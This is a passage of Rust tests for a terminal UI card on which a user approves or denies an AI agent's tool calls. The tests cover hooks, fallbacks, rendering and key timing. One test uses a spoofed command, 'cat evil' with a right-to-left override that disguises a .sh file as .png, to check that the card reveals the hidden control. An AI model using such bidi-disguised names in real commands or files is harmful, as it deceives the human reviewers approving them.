             assert(vm.tool == "shell", "the hook sees the vm")
             card.children[1] = { { text = "REVIEWED BY HOOK", style = "ui.approval.more" } }
             return card
           end)"#,
    );
    ask(&mut runtime, vec![shell_item("hk-1")]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(shown.contains("REVIEWED BY HOOK"), "{shown}");
    assert!(
        shown.contains("cargo nextest run -P rb-tui"),
        "the built-in body under the decoration:\n{shown}"
    );
}

/// A hook that raises loses the card to the built-in one, and its failure
/// is reported where every hook's is.
#[tokio::test]
async fn a_failing_render_hook_leaves_the_builtin_card_up() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"rb.ui.hook.set("approval.render", function()
             error("no card today")
           end)"#,
    );
    ask(&mut runtime, vec![shell_item("hk-2")]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("cargo nextest run -P rb-tui"),
        "the built-in card stands:\n{shown}"
    );
    let reported = eval(
        &runtime,
        r#"for _, hook in ipairs(rb.ui.hook.list()) do
             if hook.name == "approval.render" then
               return tostring(hook.last_error)
             end
           end
           return "none""#,
    );
    assert!(
        reported.as_str().unwrap_or("").ends_with("no card today"),
        "the failure is the hook list's to report: {reported:?}"
    );
}

/// A card module that exists and fails draws the Rust fallback card, and
/// after three failures in a row the module is left alone for the rest of
/// the build: the fallback is the whole card, silently.
#[tokio::test]
async fn a_broken_card_module_draws_the_rust_fallback_card() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"package.loaded["rb.ui.cards.approval"] =
             { builtin = function() error("card down") end }"#,
    );
    ask(&mut runtime, vec![shell_item("fb-1")]).await;
    for _ in 0..3 {
        let shown = screen(&mut runtime, 80, 24);
        assert!(
            shown.contains("y approve · n deny · esc deny"),
            "the Rust fallback card:\n{shown}"
        );
        assert!(
            shown.contains("run shell"),
            "it still names the call:\n{shown}"
        );
    }
    assert!(runtime.surface.approval_fallback, "the keys are its");
    let disabled = {
        let surfaces = runtime.lua.registries.surfaces.lock().unwrap();
        surfaces.unregistered_disabled("approval\u{0}builtin")
    };
    assert!(disabled, "three failures disable the module");
    // The disabled module draws the same fallback with nothing reported.
    runtime.lua.registries.effects.drain();
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("y approve · n deny · esc deny"),
        "the fallback stays:\n{shown}"
    );
    assert!(
        runtime.lua.registries.effects.is_empty(),
        "a disabled module reports nothing"
    );
    // The fallback answers: `y` approves once.
    runtime.handle_key(ch('y')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Once);
}

/// The third failure that ends the shipped card for the build says why the
/// card on screen is the minimal one, once.
#[tokio::test]
async fn the_end_of_the_shipped_card_is_explained_once() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"package.loaded["rb.ui.cards.approval"] =
             { builtin = function() error("card down") end }"#,
    );
    ask(&mut runtime, vec![shell_item("ex-1")]).await;
    for _ in 0..6 {
        screen(&mut runtime, 80, 24);
    }
    let said: Vec<String> = runtime
        .lua
        .registries
        .effects
        .drain()
        .into_iter()
        .filter_map(|effect| match effect {
            crate::lua::UiEffect::Notify(toast) => Some(toast.text),
            _ => None,
        })
        .filter(|text| text.contains("inimal card is used"))
        .collect();
    assert_eq!(said.len(), 1, "one notice: {said:?}");
    assert!(
        said[0].contains("answered no card"),
        "it says why: {said:?}"
    );
}

/// A replacement of the approval surface owns the card: `show` on the card
/// that changed, no `update` for a vm that did not, `hide` when it goes,
/// the native card and its mode off, and the native card back on restore.
#[tokio::test]
async fn a_replacement_owns_the_card_and_keeps_the_native_mode_off() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"state = { shown = {}, updated = 0, hidden = {}, win = false }
           rb.ui.replace("approval", {
             show = function(vm, card)
               state.shown[#state.shown + 1] = vm.id
               state.win = card.win.width > 0
             end,
             update = function() state.updated = state.updated + 1 end,
             hide = function(card) state.hidden[#state.hidden + 1] = card.id end,
           })"#,
    );
    ask(&mut runtime, vec![shell_item("rp-1")]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        !shown.contains("always allow"),
        "the native card drew nothing:\n{shown}"
    );
    assert_ne!(
        runtime.surface.mode, "approval",
        "the replacement keeps the approval keys off"
    );
    assert_eq!(
        eval(
            &runtime,
            "return { shown = state.shown, updated = state.updated,\n             hidden = #state.hidden, win = state.win }",
        ),
        serde_json::json!({ "shown": ["rp-1"], "updated": 0, "hidden": 0, "win": true }),
        "one show, with the input panel's rect as the card's win"
    );
    assert_eq!(
        runtime.surface.approval_reviewable, None,
        "nothing the replacement drew is reviewable"
    );
    // The same card on the next frame is no call at all.
    screen(&mut runtime, 80, 24);
    assert_eq!(
        eval(&runtime, "return state.shown"),
        serde_json::json!(["rp-1"]),
        "no second show for the same vm"
    );
    // The front card changes: the old one hides, the new one shows.
    ask(&mut runtime, vec![shell_item("rp-2")]).await;
    screen(&mut runtime, 80, 24);
    assert_eq!(
        eval(&runtime, "return { state.shown, state.hidden }"),
        serde_json::json!([["rp-1", "rp-2"], ["rp-1"]])
    );
    // The batch drains: the last card hides, nothing shows.
    runtime.before_lua();
    eval(
        &runtime,
        r#"assert(rb.ui.approval.answer("rp-2", { kind = "deny" }) == true)"#,
    );
    runtime.pump_ui_effects().await.expect("pump");
    screen(&mut runtime, 80, 24);
    assert_eq!(
        eval(&runtime, "return { state.shown, state.hidden }"),
        serde_json::json!([["rp-1", "rp-2"], ["rp-1", "rp-2"]])
    );
    // Restore: the native card is the card again, with its mode.
    eval(&runtime, r#"rb.ui.restore("approval")"#);
    ask(&mut runtime, vec![shell_item("rp-3")]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("always allow"),
        "the native card draws again:\n{shown}"
    );
    assert_eq!(runtime.surface.mode, "approval", "its keys are back");
}

/// A replaced card's `card.answer` is `rb.ui.approval.answer` bound to the
/// card: once with an edit, session, and always at a named stop.
#[tokio::test]
async fn a_replaced_card_answers_once_session_always_and_an_edit() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"held = nil
           rb.ui.replace("approval", {
             show = function(vm, card) held = card end,
             hide = function() end,
           })"#,
    );
    // `session`: the standing allow of the session.
    ask(&mut runtime, vec![shell_item("ra-1")]).await;
    screen(&mut runtime, 80, 24);
    runtime.before_lua();
    eval(
        &runtime,
        r#"assert(held ~= nil and held.id == "ra-1")
           assert(held.answer({ kind = "session" }) == true)"#,
    );
    runtime.pump_ui_effects().await.expect("pump");
    let decision = last_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Session);
    // `always` at a named stop.
    ask(&mut runtime, vec![shell_item("ra-2")]).await;
    screen(&mut runtime, 80, 24);
    runtime.before_lua();
    eval(
        &runtime,
        r#"assert(held.id == "ra-2")
           assert(held.answer({ kind = "always", scope = "project",
             breadth = "program" }) == true)"#,
    );
    runtime.pump_ui_effects().await.expect("pump");
    let decision = last_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Project);
    assert_eq!(decision.grant, Some(GrantBreadth::Program));
    // `once` with the call edited: the answer runs what it was given.
    ask(&mut runtime, vec![shell_item("ra-3")]).await;
    screen(&mut runtime, 80, 24);
    runtime.before_lua();
    eval(
        &runtime,
        r#"assert(held.id == "ra-3")
           assert(held.answer({ kind = "once",
             args = { command = "cargo nextest run -P rb-engine" } }) == true)"#,
    );
    runtime.pump_ui_effects().await.expect("pump");
    let decision = last_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved);
    assert_eq!(decision.scope, ApprovalScope::Once);
    assert_eq!(
        decision.input,
        Some(serde_json::json!({ "command": "cargo nextest run -P rb-engine" })),
        "the call runs as the replacement answered it"
    );
    // An answer the card does not offer is refused, not sent.
    let answered = |requests: &[ClientRequest]| {
        requests
            .iter()
            .filter(|r| matches!(r, ClientRequest::BatchApprovalResponse { .. }))
            .count()
    };
    let before = answered(&sent(&log).await);
    ask(&mut runtime, vec![shell_item("ra-4")]).await;
    screen(&mut runtime, 80, 24);
    runtime.before_lua();
    eval(
        &runtime,
        r#"local ok, err = held.answer({ kind = "always", breadth = "nope" })
           assert(ok == nil, "the answer was refused")
           return err"#,
    );
    runtime.pump_ui_effects().await.expect("pump");
    assert_eq!(
        answered(&sent(&log).await),
        before,
        "nothing was sent for a breadth the card does not offer"
    );
}

/// A replaced card's `card.close` hands this one card back to the native
/// one — its keys answer it — and a batch that moves on takes the card
/// back to the replacement.
#[tokio::test]
async fn a_replaced_cards_close_hands_one_card_back() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r#"state = { shown = {}, hidden = {} }
           keeper = nil
           rb.ui.replace("approval", {
             show = function(vm, card)
               state.shown[#state.shown + 1] = vm.id
               keeper = card
             end,
             hide = function(card) state.hidden[#state.hidden + 1] = card.id end,
           })"#,
    );
    ask(&mut runtime, vec![shell_item("cl-1")]).await;
    screen(&mut runtime, 80, 24);
    // Close: the native card takes this one card back.
    eval(&runtime, r#"keeper.close()"#);
    runtime.pump_ui_effects().await.expect("pump");
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("always allow"),
        "the native card drew the handed-back card:\n{shown}"
    );
    assert_eq!(runtime.surface.mode, "approval", "its keys answer it");
    // A handed-back card waits out the quiet gap (a test of its own).
    runtime.surface.approval_quiet = Default::default();
    runtime.handle_key(ch('y')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(decision.approved, "`y` answered the native card");
    // The next card is the replacement's again.
    ask(&mut runtime, vec![shell_item("cl-2")]).await;
    screen(&mut runtime, 80, 24);
    assert_eq!(
        eval(&runtime, "return { state.shown, state.hidden }"),
        serde_json::json!([["cl-1", "cl-2"], ["cl-1"]]),
        "the close hid the first card, the new front showed again"
    );
    assert_ne!(
        runtime.surface.mode, "approval",
        "the replacement has the keys again"
    );
}

/// A replacement whose `show` raises must not leave the card invisible and
/// unanswerable: the card goes back to the native one, which draws it and
/// whose keys answer it. The same holds for an `update` that raises.
#[tokio::test]
async fn a_replacement_that_raises_hands_the_card_back() {
    for broken in ["show", "update"] {
        let (_dir, mut runtime, log) = make_runtime_logging().await;
        runtime.surface.mode = "normal".into();
        let spec = if broken == "show" {
            r#"{ show = function() error("x") end }"#
        } else {
            r#"{ show = function() end, update = function() error("x") end }"#
        };
        eval(&runtime, &format!(r#"rb.ui.replace("approval", {spec})"#));
        ask(&mut runtime, vec![shell_item("rz-1")]).await;
        screen(&mut runtime, 80, 24);
        if broken == "update" {
            // The vm changes under the card: the unfold calls `update`.
            runtime.surface.approval_expanded = true;
            screen(&mut runtime, 80, 24);
        }
        runtime.pump_ui_effects().await.expect("pump");
        let shown = screen(&mut runtime, 80, 24);
        assert!(
            shown.contains("always allow"),
            "{broken}: the native card draws the card:\n{shown}"
        );
        assert_eq!(
            runtime.surface.mode, "approval",
            "{broken}: its keys are on"
        );
        // A handed-back card waits out the quiet gap (a test of its own).
        runtime.surface.approval_quiet = Default::default();
        runtime.handle_key(ch('y')).await.unwrap();
        let decision = one_decision(&sent(&log).await).expect("a response");
        assert!(decision.approved, "{broken}: `y` answered the native card");
    }
}

/// A card with no room to draw anything says so on one line; no positive
/// key answers it (a denial still does: it needs no card to be seen).
#[tokio::test]
async fn a_card_with_no_room_says_so() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("sm-1")]).await;
    let shown = screen(&mut runtime, 80, 2);
    assert!(shown.contains("terminal too small to answer"), "{shown}");
    runtime.handle_key(ch('y')).await.unwrap();
    assert!(
        one_decision(&sent(&log).await).is_none(),
        "y answered nothing"
    );
}

/// Bidirectional controls in a command, a path or an argument reorder what
/// is drawn around them: the card shows each as its code point instead.
#[tokio::test]
async fn bidi_controls_show_as_code_points_on_the_card() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    let mut shell = shell_item("bd-1");
    shell.args = serde_json::json!({ "command": "cat evil\u{202E}gnp.sh" });
    shell.grants = None;
    ask(&mut runtime, vec![shell]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        !shown.contains('\u{202E}'),
        "the control is not drawn:\n{shown}"
    );
    assert!(
        shown.contains("cat evil\u{2039}U+202E\u{203a}gnp.sh"),
        "{shown}"
    );
    // An argument and a path.
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    let mut item = shell_item("bd-2");
    item.tool_name = "read_file".into();
    item.args = serde_json::json!({ "path": "a\u{2066}b", "note": "x\u{202A}y" });
    item.grants = None;
    item.editable = None;
    ask(&mut runtime, vec![item]).await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        !shown.contains('\u{2066}') && !shown.contains('\u{202A}'),
        "{shown}"
    );
    assert!(
        shown.contains("a\u{2039}U+2066\u{203a}b"),
        "the title:\n{shown}"
    );
    assert!(
        shown.contains("x\u{2039}U+202A\u{203a}y"),
        "the argument:\n{shown}"
    );
}

/// A card handed back to the native one comes up while the user may be
/// typing: its keys wait out the quiet gap, as a card that just arrived
/// does. Both ways back: `card.close()` and a replacement that leaves.
#[tokio::test]
async fn a_handed_back_card_waits_out_the_quiet_gap() {
    for how in ["close", "restore"] {
        let (_dir, mut runtime, log) = make_runtime_logging().await;
        runtime.surface.mode = "normal".into();
        eval(
            &runtime,
            r#"keeper = nil
               rb.ui.replace("approval", {
                 show = function(vm, card) keeper = card end,
               })"#,
        );
        ask(&mut runtime, vec![shell_item("qg-1")]).await;
        screen(&mut runtime, 80, 24);
        if how == "close" {
            eval(&runtime, "keeper.close()");
            runtime.pump_ui_effects().await.expect("pump");
        } else {
            eval(&runtime, r#"rb.ui.restore("approval")"#);
        }
        screen(&mut runtime, 80, 24);
        assert_eq!(runtime.surface.mode, "approval", "{how}: its keys are on");
        // The user was typing `y` into the input: inside the gap it answers
        // nothing.
        runtime.handle_key(ch('y')).await.unwrap();
        assert!(
            one_decision(&sent(&log).await).is_none(),
            "{how}: a key inside the gap approved the call"
        );
        // After the gap it answers.
        runtime.surface.approval_quiet = Default::default();
        runtime.handle_key(ch('y')).await.unwrap();
        assert!(
            one_decision(&sent(&log).await).is_some(),
            "{how}: then it does"
        );
    }
}

/// A group the surface declares restyles the card: the cells of the call's
/// command draw in what `ui.approval.command` is set to.
#[tokio::test]
async fn a_group_restyles_the_card() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    eval(
        &runtime,
        r##"rb.ui.hl.set("ui.approval.command", { fg = "#12ab34" })"##,
    );
    ask(&mut runtime, vec![shell_item("gr-1")]).await;
    let mut terminal = ratatui::Terminal::new(TestBackend::new(80, 24)).unwrap();
    terminal
        .draw(|frame| runtime.draw(frame).expect("draw ok"))
        .unwrap();
    let buffer = terminal.backend().buffer().clone();
    let mut found = false;
    for y in 0..buffer.area.height {
        let row: String = (0..buffer.area.width)
            .map(|x| buffer[(x, y)].symbol().to_string())
            .collect();
        if let Some(at) = row.find("cargo nextest") {
            let x = row[..at].chars().count() as u16;
            found = buffer[(x, y)].fg == ratatui::style::Color::Rgb(0x12, 0xab, 0x34);
            break;
        }
    }
    assert!(found, "the command draws in ui.approval.command");
}

/// The card is drawn in Lua once, not twice per frame: many frames of the
/// same card are one render, and a resize, an unfold, a change of options
/// or of highlights each draw it again.
#[tokio::test]
async fn the_card_is_drawn_in_lua_once_and_again_only_on_a_change() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("rc-1")]).await;
    // The first frames settle what the card learns of its own drawing (it
    // is reviewable once it has been drawn).
    for _ in 0..3 {
        screen(&mut runtime, 80, 24);
    }
    let settled = runtime.lua.approval_card_renders();
    assert!(settled >= 1, "the card was drawn");
    for _ in 0..10 {
        screen(&mut runtime, 80, 24);
    }
    assert_eq!(
        runtime.lua.approval_card_renders(),
        settled,
        "ten frames of one card are no render"
    );
    screen(&mut runtime, 100, 24);
    let resized = runtime.lua.approval_card_renders();
    assert!(resized > settled, "a new width draws the card again");
    runtime.handle_key(ch('d')).await.unwrap();
    screen(&mut runtime, 100, 24);
    let unfolded = runtime.lua.approval_card_renders();
    assert!(unfolded > resized, "unfolding draws it again");
    eval(&runtime, r#"rb.opt.ui.approval = { compact = true }"#);
    screen(&mut runtime, 100, 24);
    let configured = runtime.lua.approval_card_renders();
    assert!(configured > unfolded, "an option draws it again");
    eval(
        &runtime,
        r##"rb.ui.hl.set("ui.approval.body", { fg = "#010203" })"##,
    );
    screen(&mut runtime, 100, 24);
    assert!(
        runtime.lua.approval_card_renders() > configured,
        "a highlight draws it again"
    );
}

/// The card's vm (the args and the preview, up to half a megabyte) is
/// serialized and hashed when what it is built from changed, not on every
/// frame of a card that sits there.
#[tokio::test]
async fn the_approval_vm_is_built_again_only_on_a_change() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("vb-1")]).await;
    for _ in 0..3 {
        screen(&mut runtime, 80, 24);
    }
    let settled = runtime.lua.approval_vm_builds();
    assert!(settled >= 1, "the vm was built");
    for _ in 0..10 {
        screen(&mut runtime, 80, 24);
    }
    assert_eq!(
        runtime.lua.approval_vm_builds(),
        settled,
        "ten frames of one card build the vm no more"
    );
    runtime.handle_key(ch('d')).await.unwrap();
    screen(&mut runtime, 80, 24);
    let unfolded = runtime.lua.approval_vm_builds();
    assert!(unfolded > settled, "unfolding builds it again");
    // The call itself changes under the card: its args are what the vm
    // carries, so the vm is built again.
    runtime.snapshot.approval.batch[0].args = serde_json::json!({ "command": "ls -la" });
    for _ in 0..3 {
        screen(&mut runtime, 80, 24);
    }
    assert!(
        runtime.lua.approval_vm_builds() > unfolded,
        "a change to the call builds it again"
    );
    assert!(
        screen(&mut runtime, 80, 24).contains("ls -la"),
        "and the card shows the new call"
    );
}

/// The vm does not carry what the draw learns of itself (`reviewable`): the
/// frame after the first draw builds no second vm and no second card.
#[tokio::test]
async fn the_first_draw_does_not_change_the_vm() {
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    ask(&mut runtime, vec![shell_item("fd-1")]).await;
    screen(&mut runtime, 80, 24);
    let (builds, renders) = (
        runtime.lua.approval_vm_builds(),
        runtime.lua.approval_card_renders(),
    );
    screen(&mut runtime, 80, 24);
    assert_eq!(runtime.lua.approval_vm_builds(), builds, "no second vm");
    assert_eq!(
        runtime.lua.approval_card_renders(),
        renders,
        "no second card"
    );
    runtime.before_lua();
    assert_eq!(
        eval(&runtime, "return rb.ui.approval.view().reviewable == nil"),
        serde_json::Value::Bool(true),
        "the view has no reviewable field"
    );
}

/// A split diff layout halves what each side shows; the approval card is
/// where the user approves the text, so it draws the preview unified
/// whatever `rb.opt.ui.tool.diff.layout` says, and a line that is longer
/// than half the card is whole on it.
#[tokio::test]
async fn the_preview_is_unified_so_a_long_line_is_whole_on_the_card() {
    let long = "let value = compute_the_thing(first_argument, second_argument, third_argument, fourth_argument);";
    assert!(long.len() > 90);
    let preview =
        format!("@@edit_file@@\nsrc/main.rs +1 -1\n@ -10,1 +10,1\n-10\told\n+10\t{long}\n");
    let (_dir, mut runtime, _rx) = make_runtime().await;
    eval(
        &runtime,
        r#"rb.opt.ui.tool = { diff = { layout = "split", split_min_width = 40 } }"#,
    );
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: "un-1".into(),
            session_id: "s-1".into(),
            tool_name: "edit_file".into(),
            args: serde_json::json!({ "path": "src/main.rs" }),
            cwd: Some("/home/u/proj".into()),
            has_preview: true,
            preview: Some(rb_schema::approval::ApprovalPreview {
                tool_use_id: "un-1".into(),
                args: serde_json::json!({ "path": "src/main.rs" }),
                text: preview,
                revision: None,
            }),
            ..Default::default()
        });
    let shown = screen(&mut runtime, 140, 30);
    assert!(
        shown.contains(long),
        "the whole line is on the card:\n{shown}"
    );
    assert!(!shown.contains('…'), "nothing is ellipsized:\n{shown}");
}

/// The letters of a screen, in reading order: a long line that wrapped over
/// several rows reads as one run, whatever the borders and the gutters
/// between its rows are.
fn letters(shown: &str) -> String {
    shown.chars().filter(char::is_ascii_alphabetic).collect()
}

/// An edit card up on `preview` (the daemon's marker payload).
async fn an_edit_card_on(runtime: &mut TuiRuntime, id: &str, preview: String) {
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: id.into(),
            session_id: "s-1".into(),
            tool_name: "edit_file".into(),
            args: serde_json::json!({ "path": "src/main.rs" }),
            cwd: Some("/home/u/proj".into()),
            has_preview: true,
            preview: Some(rb_schema::approval::ApprovalPreview {
                tool_use_id: id.into(),
                args: serde_json::json!({ "path": "src/main.rs" }),
                text: preview,
                revision: None,
            }),
            ..Default::default()
        });
    runtime.surface.approval_quiet = Default::default();
}

/// A diff line wider than the card continues on the rows below it, so the
/// whole line the user approves is on the card, and its continuations carry
/// a mark where the sign stands.
#[tokio::test]
async fn a_diff_line_wider_than_the_card_wraps_and_is_whole() {
    let line: String = ('a'..='j').cycle().take(300).collect();
    let preview =
        format!("@@edit_file@@\nsrc/main.rs +1 -1\n@ -10,1 +10,1\n-10\told\n+10\t{line}\n");
    let (_dir, mut runtime, _rx) = make_runtime().await;
    an_edit_card_on(&mut runtime, "wr-1", preview).await;
    let shown = screen(&mut runtime, 100, 40);
    assert!(
        letters(&shown).contains(&line),
        "all 300 columns are on the card:\n{shown}"
    );
    assert!(
        shown.contains("\u{21aa}"),
        "a wrapped row says it continues the line above:\n{shown}"
    );
    assert!(
        !shown.contains('\u{2026}'),
        "nothing is ellipsized:\n{shown}"
    );
}

/// A shell command is shown as it is: a token wider than the card is broken
/// by cells (nothing clipped), and runs of spaces stay runs.
#[tokio::test]
async fn a_command_is_shown_exactly_a_long_token_and_double_spaces() {
    let token = "Q".repeat(200);
    let command = format!("ls  -la   {token}  tail");
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    let mut item = shell_item("ex-1");
    item.grants = None;
    item.args = serde_json::json!({ "command": command });
    ask(&mut runtime, vec![item]).await;
    let shown = screen(&mut runtime, 80, 40);
    assert_eq!(
        shown.matches('Q').count(),
        200,
        "every cell of the token is on the card:\n{shown}"
    );
    assert!(
        shown.contains("ls  -la   Q"),
        "the spaces are kept:\n{shown}"
    );
    assert!(shown.contains("Q  tail"), "the spaces are kept:\n{shown}");
}

/// A generic tool's argument is capped when folded and whole when
/// expanded.
#[tokio::test]
async fn an_expanded_argument_shows_every_character() {
    let query = format!("SELECT {}", "Z".repeat(500));
    let (_dir, mut runtime, _rx) = make_runtime().await;
    runtime.surface.mode = "normal".into();
    let mut item = shell_item("ar-1");
    item.tool_name = "mcp__db__query".into();
    item.args = serde_json::json!({ "query": query, "limit": null });
    item.editable = None;
    ask(&mut runtime, vec![item]).await;
    let folded = screen(&mut runtime, 100, 40);
    assert!(
        folded.matches('Z').count() < 500 && folded.contains('\u{2026}'),
        "folded, the value is cut and says so:\n{folded}"
    );
    assert!(
        folded.contains("limit: null"),
        "a null argument shows as null:\n{folded}"
    );
    runtime.surface.approval_expanded = true;
    let expanded = screen(&mut runtime, 100, 40);
    assert_eq!(
        expanded.matches('Z').count(),
        500,
        "expanded, all of it:\n{expanded}"
    );
}

/// An expanded diff of several screens is reachable to its last row by
/// scrolling, the card says where it is, and `d` says it folds.
#[tokio::test]
async fn a_long_diff_is_reachable_by_scrolling() {
    const ROWS: u16 = 200;
    const STEPS: u16 = 26;
    let mut preview = format!("@@edit_file@@\nsrc/main.rs +{ROWS} -0\n@ -0,0 +1,{ROWS}\n");
    for at in 1..=ROWS {
        preview.push_str(&format!("+{at}\tmarker_{at}_end\n"));
    }
    let (_dir, mut runtime, _rx) = make_runtime().await;
    an_edit_card_on(&mut runtime, "th-1", preview).await;
    runtime.surface.approval_expanded = true;
    let mut seen = std::collections::BTreeSet::new();
    let mut last = String::new();
    for step in 0..STEPS {
        runtime
            .surface
            .scroll_offsets
            .insert("input".into(), step * 9);
        let shown = screen(&mut runtime, 100, 30);
        for at in 1..=ROWS {
            if shown.contains(&format!("marker_{at}_end")) {
                seen.insert(at);
            }
        }
        last = shown;
    }
    assert_eq!(seen.len(), usize::from(ROWS), "every row is reachable");
    assert!(
        last.contains("rows ") && last.contains(" of 20"),
        "the card says where it is:\n{last}"
    );
    assert!(
        last.contains("d fold"),
        "the hint says what `d` does:\n{last}"
    );
    // `k` from the end moves up: the offset was kept where it shows.
    runtime.handle_key(ch('k')).await.unwrap();
    let after = runtime
        .surface
        .scroll_offsets
        .get("input")
        .copied()
        .unwrap_or(0);
    assert!(after < STEPS * 9, "k scrolls up from the end ({after})");
}

/// An edit card up with a preview payload, for the tests that break what
/// draws it.
async fn an_edit_card_up(runtime: &mut TuiRuntime, id: &str) {
    runtime.surface.mode = "approval".into();
    runtime
        .snapshot
        .approval
        .batch
        .push(crate::state::ApprovalRequestView {
            approval_id: id.into(),
            session_id: "s-1".into(),
            tool_name: "edit_file".into(),
            args: serde_json::json!({ "path": "src/main.rs" }),
            cwd: Some("/home/u/proj".into()),
            has_preview: true,
            preview: Some(rb_schema::approval::ApprovalPreview {
                tool_use_id: id.into(),
                args: serde_json::json!({ "path": "src/main.rs" }),
                text: "@@edit_file@@\nsrc/main.rs +1 -1\n@ -1,1 +1,1\n-1\told\n+1\tnew\n"
                    .to_string(),
                revision: None,
            }),
            ..Default::default()
        });
    runtime.surface.approval_quiet = Default::default();
}

/// A preview that raises or answers garbage keeps the card up with a
/// warning row in the diff's place, and the keys answer it.
#[tokio::test]
async fn a_failing_preview_leaves_the_card_up_with_a_warning_and_y_answers() {
    for broken in [
        r#"error("the diff broke")"#,
        r#"return { rows = 5 }"#,
        r#"return { rows = { 5 } }"#,
    ] {
        let (_dir, mut runtime, log) = make_runtime_logging().await;
        eval(
            &runtime,
            &format!(
                r#"require("rb.ui.renderers.tools.diff").approval_preview_rows =
                     function() {broken} end"#
            ),
        );
        an_edit_card_up(&mut runtime, "fp-1").await;
        let shown = screen(&mut runtime, 80, 24);
        assert!(
            shown.contains("no diff available"),
            "{broken}: the card says the diff is not there:\n{shown}"
        );
        assert!(
            shown.contains("src/main.rs"),
            "{broken}: the call:\n{shown}"
        );
        runtime.handle_key(ch('y')).await.unwrap();
        let decision = one_decision(&sent(&log).await).expect("a response");
        assert!(decision.approved, "{broken}: y answers the card");
    }
}

/// A preview that never returns trips the card's deadline; the card the
/// user gets is Rust's minimal one, naming the call, and y, n and Esc
/// answer it.
#[tokio::test]
async fn a_preview_that_hangs_leaves_the_fallback_card_and_the_keys_answer() {
    let (_dir, mut runtime, log) = make_runtime_logging().await;
    eval(
        &runtime,
        r#"require("rb.ui.renderers.tools.diff").approval_preview_rows =
             function() while true do end end"#,
    );
    an_edit_card_up(&mut runtime, "fp-2").await;
    let shown = screen(&mut runtime, 80, 24);
    assert!(
        shown.contains("src/main.rs") && shown.contains("y approve"),
        "the fallback card names the call and its keys:\n{shown}"
    );
    runtime.handle_key(ch('n')).await.unwrap();
    let decision = one_decision(&sent(&log).await).expect("a response");
    assert!(!decision.approved, "n denies the fallback card");
}
